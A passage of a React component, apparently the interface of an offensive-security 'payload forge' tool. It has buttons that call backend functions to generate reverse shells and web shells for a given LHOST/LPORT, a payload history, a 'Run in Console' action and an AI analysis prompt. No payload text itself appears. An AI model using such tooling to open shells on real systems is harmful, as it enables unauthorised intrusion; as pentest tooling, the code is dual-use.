                Available encoders: {serverEncoders.map((e: any) => (typeof e === 'string' ? e : e?.name || String(e))).join(', ')}
              </div>
              <div className="grid grid-cols-2 gap-2">
                <button
                  type="button"
                  disabled={busy}
                  onClick={async () => {
                    setBusy(true);
                    try {
                      const res = await generateReverseShell(form.lhost || '127.0.0.1', Number(form.lport || 4444), shellLang);
                      setOutput(typeof res === 'string' ? res : JSON.stringify(res, null, 2));
                    } catch (e: any) {
                      showToast(getApiErrorMessage(e, 'Reverse shell API failed'), 'error');
                    } finally {
                      setBusy(false);
                    }
                  }}
                  className="py-2.5 rounded-xl bg-purple-500/20 hover:bg-purple-500/30 border border-purple-500/40 text-purple-200 text-xs font-black uppercase tracking-wider"
                >
                  Gen Reverse Shell
                </button>
                <button
                  type="button"
                  disabled={busy}
                  onClick={async () => {
                    setBusy(true);
                    try {
                      const res = await generateWebShell(webShellLang);
                      setOutput(typeof res === 'string' ? res : JSON.stringify(res, null, 2));
                    } catch (e: any) {
                      showToast(getApiErrorMessage(e, 'Web shell API failed'), 'error');
                    } finally {
                      setBusy(false);
                    }
                  }}
                  className="py-2.5 rounded-xl bg-cyan-500/20 hover:bg-cyan-500/30 border border-cyan-500/40 text-cyan-200 text-xs font-black uppercase tracking-wider"
                >
                  Gen Web Shell
                </button>
              </div>
            </div>
          )}

          {/* Recent Payloads History */}
          {history.length > 0 && (
            <div className="bg-panel/20 backdrop-blur-md border border-slate-800/60 p-5 rounded-2xl space-y-3">
              <div className="flex justify-between items-center">
                <h4 className="text-[10px] font-bold text-slate-400 uppercase tracking-widest flex items-center gap-1.5">
                  <History className="w-3.5 h-3.5" /> Recent Forge History
                </h4>
                <button
                  onClick={() => {
                    clearHistory();
                  }}
                  className="text-[9px] text-slate-600 hover:text-alert-red font-bold uppercase transition-colors"
                >
                  Clear
                </button>
              </div>

              <div className="space-y-2 max-h-[160px] overflow-y-auto custom-scrollbar">
                {history.slice(0, 8).map((h, i) => (
                  <div
                    key={i}
                    onClick={() => {
                      setForm(prev => ({
                        ...prev,
                        payload_type: h.payload,
                        format: h.format || prev.format,
                        lhost: h.lhost || prev.lhost,
                        lport: h.lport || prev.lport
                      }));
                      setOutput(`[*] LOADED FROM HISTORY:\n${h.command || h.payload}`);
                      showToast('Loaded past configuration', 'info');
                    }}
                    className="text-[10px] font-mono text-slate-400 p-2.5 bg-deep/40 hover:bg-deep/80 rounded-xl border border-slate-800/50 cursor-pointer transition-all hover:border-nexus-blue/30"
                  >
                    <div className="text-white font-bold truncate">{h.payload}</div>
                    <div className="flex justify-between text-slate-500 text-[9px] mt-1">
                      <span>
                        {h.lhost}:{h.lport} ({h.format})
                      </span>
                      <span>{new Date(h.timestamp).toLocaleTimeString()}</span>
                    </div>
                  </div>
                ))}
              </div>
            </div>
          )}
        </div>

        {/* Right Output Console Viewport */}
        <div className="xl:col-span-7 flex flex-col">
          <div className="bg-black/70 border border-slate-800 rounded-2xl flex-1 flex flex-col shadow-2xl overflow-hidden min-h-[550px]">
            {/* Viewport Header */}
            <div className="p-4 border-b border-slate-800 bg-slate-900/50 flex flex-wrap justify-between items-center gap-2">
              <div className="flex items-center gap-2">
                <FileCode className="w-4 h-4 text-nexus-blue" />
                <span className="text-[10px] font-black text-white uppercase tracking-widest">
                  Forge Terminal Output Interface
                </span>
              </div>

              {output && (
                <div className="flex items-center gap-3">
                  <button
                    onClick={() => copyToClipboard()}
                    className="text-[10px] font-black text-cyber-lime hover:underline uppercase tracking-wider flex items-center gap-1 transition-all"
                  >
                    <Copy className="w-3 h-3" /> Copy
                  </button>
                  <button
                    onClick={() => runInTerminal()}
                    className="text-[10px] font-black text-nexus-blue hover:underline uppercase tracking-wider flex items-center gap-1 transition-all"
                  >
                    <TermIcon className="w-3 h-3" /> Run in Console
                  </button>
                  <button
                    onClick={downloadOutput}
                    className="text-[10px] font-black text-slate-300 hover:text-white uppercase tracking-wider flex items-center gap-1 transition-all"
                    title="Download output as text file"
                  >
                    <Download className="w-3 h-3" /> Export
                  </button>
                  <button
                    onClick={() => setOutput('')}
                    className="text-[10px] font-bold text-slate-500 hover:text-alert-red transition-colors"
                  >
                    Clear
                  </button>
                </div>
              )}
            </div>

            {/* Viewport Content */}
            <div className="flex-1 p-6 font-mono text-xs leading-relaxed text-slate-300 overflow-y-auto custom-scrollbar">
              {output ? (
                <pre className="whitespace-pre-wrap break-all text-slate-200">
                  <code>{output}</code>
                </pre>
              ) : (
                <div className="h-full flex flex-col items-center justify-center text-center p-12 text-slate-600 space-y-4">
                  <Cpu className="w-14 h-14 opacity-25 animate-pulse text-nexus-blue" />
                  <p className="tracking-widest uppercase font-bold text-xs">
                    Awaiting Forge Sequence Initiation...
                  </p>
                  <p className="text-[11px] text-slate-600 max-w-sm">
                    Select a template, customize LHOST/LPORT parameters on the left, or pick a tactical automation script to inspect.
                  </p>
                </div>
              )}
            </div>

            {/* Viewport Footer */}
            {output && onAsk && (
              <div className="p-3 border-t border-slate-800/80 bg-slate-900/30 flex justify-between items-center">
                <span className="text-[10px] text-slate-500 font-mono">
                  {output.split('\n').length} lines | {output.length} characters
                </span>
                <button
                  onClick={() =>
                    onAsk(
                      `Tactical analysis for the following generated exploit/script syntax:\n\n${output.slice(
                        0,
                        1000
                      )}\n\nExplain how this script works, prerequisites, and defensive detection methods.`
                    )
                  }
                  className="px-3 py-1 bg-purple-500/10 hover:bg-purple-500/20 text-purple-400 border border-purple-500/30 rounded-lg text-[10px] font-bold uppercase tracking-wider transition-all flex items-center gap-1"
                >
                  <Sparkles className="w-3 h-3" /> Ask AI Security Analysis
                </button>
              </div>
            )}
          </div>
        </div>
      </div>
    </div>
  );
}
